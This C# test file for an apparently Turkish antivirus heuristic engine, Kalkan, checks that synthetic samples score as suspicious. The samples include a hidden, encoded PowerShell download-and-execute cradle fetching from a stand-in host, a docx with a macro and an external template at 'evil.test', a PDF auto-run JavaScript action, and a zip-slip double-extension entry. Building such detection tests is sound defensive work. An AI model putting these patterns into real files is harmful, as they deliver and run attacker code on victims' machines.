using System.IO.Compression;
using System.Text;
using Kalkan.Core.Engines;
using Kalkan.Core.Scanning;
using Kalkan.Engines.Heuristics;
using Kalkan.Tests.TestSupport;

namespace Kalkan.Tests.Engines;

/// <summary>
/// FAZ 12: Betik (PS1/VBS/BAT), belge (Office OpenXML, PDF) ve arşiv (ZIP) sezgisel analiz testleri.
/// </summary>
public sealed class ScriptDocumentArchiveTests : IDisposable
{
    private readonly TempDirectory _temp = new();
    private readonly HeuristicEngine _engine = new();

    public void Dispose() => _temp.Dispose();

    private static CancellationToken Ct => TestContext.Current.CancellationToken;

    private async Task<EngineResult> ScanFileAsync(string path)
    {
        var fi = new FileInfo(path);
        var target = new ScanTarget(path, path, fi.Length, default, () => File.OpenRead(path));
        return await _engine.ScanAsync(target, Ct);
    }

    [Fact]
    public async Task PowerShell_download_cradle_with_hidden_encoded_flags_scores_suspicious()
    {
        string ps1 = _temp.WriteFile("dropper.ps1", "powershell -w hidden -ep bypass -enc AAAA; iex ((New-Object Net.WebClient).DownloadString('https://x/p'))");

        EngineResult result = await ScanFileAsync(ps1);

        result.Kind.ShouldBe(EngineResultKind.Suspicious);
        result.Score.ShouldBeGreaterThanOrEqualTo(60);
    }

    [Fact]
    public async Task Benign_script_returns_clean()
    {
        string ps1 = _temp.WriteFile("merhaba.ps1", "Write-Host 'Merhaba Kalkan'");

        EngineResult result = await ScanFileAsync(ps1);

        result.Kind.ShouldBe(EngineResultKind.Clean);
    }

    [Fact]
    public async Task Disguised_macro_and_external_template_in_docx_scores_suspicious()
    {
        string docx = Path.Combine(_temp.Path, "fatura.docx");
        using (ZipArchive zip = ZipFile.Open(docx, ZipArchiveMode.Create))
        {
            using (var w = new StreamWriter(zip.CreateEntry("word/vbaProject.bin").Open()))
            {
                await w.WriteAsync("VBA");
            }

            using (var w = new StreamWriter(zip.CreateEntry("word/_rels/settings.xml.rels").Open()))
            {
                await w.WriteAsync("<Relationships><Relationship TargetMode=\"External\" Target=\"https://evil.test/t.dotm\"/></Relationships>");
            }
        }

        EngineResult result = await ScanFileAsync(docx);

        result.Kind.ShouldBe(EngineResultKind.Suspicious);
        result.Score.ShouldBeGreaterThanOrEqualTo(60);
    }

    [Fact]
    public async Task Pdf_with_OpenAction_and_JavaScript_scores_suspicious_while_clean_pdf_is_clean()
    {
        string badPdf = _temp.WriteFile("ek.pdf", "%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj");
        string okPdf = _temp.WriteFile("rapor.pdf", "%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj");

        (await ScanFileAsync(badPdf)).Kind.ShouldBe(EngineResultKind.Suspicious);
        (await ScanFileAsync(okPdf)).Kind.ShouldBe(EngineResultKind.Clean);
    }

    [Fact]
    public async Task Zip_with_zip_slip_and_double_extension_executable_scores_suspicious()
    {
        string zipPath = Path.Combine(_temp.Path, "belge.zip");
        using (ZipArchive zip = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            using (var w = new StreamWriter(zip.CreateEntry("../fatura.pdf.exe").Open(), Encoding.UTF8))
            {
                await w.WriteAsync("dummy");
            }
        }

        EngineResult result = await ScanFileAsync(zipPath);

        result.Kind.ShouldBe(EngineResultKind.Suspicious);
        result.Score.ShouldBeGreaterThanOrEqualTo(60);
    }

    [Fact]
    public async Task Clean_zip_with_plain_text_returns_clean()
    {
        string zipPath = Path.Combine(_temp.Path, "notlar.zip");
        using (ZipArchive zip = ZipFile.Open(zipPath, ZipArchiveMode.Create))
        {
            using (var w = new StreamWriter(zip.CreateEntry("not.txt").Open(), Encoding.UTF8))
            {
                await w.WriteAsync("Temiz metin");
            }
        }

        EngineResult result = await ScanFileAsync(zipPath);

        result.Kind.ShouldBe(EngineResultKind.Clean);
    }
}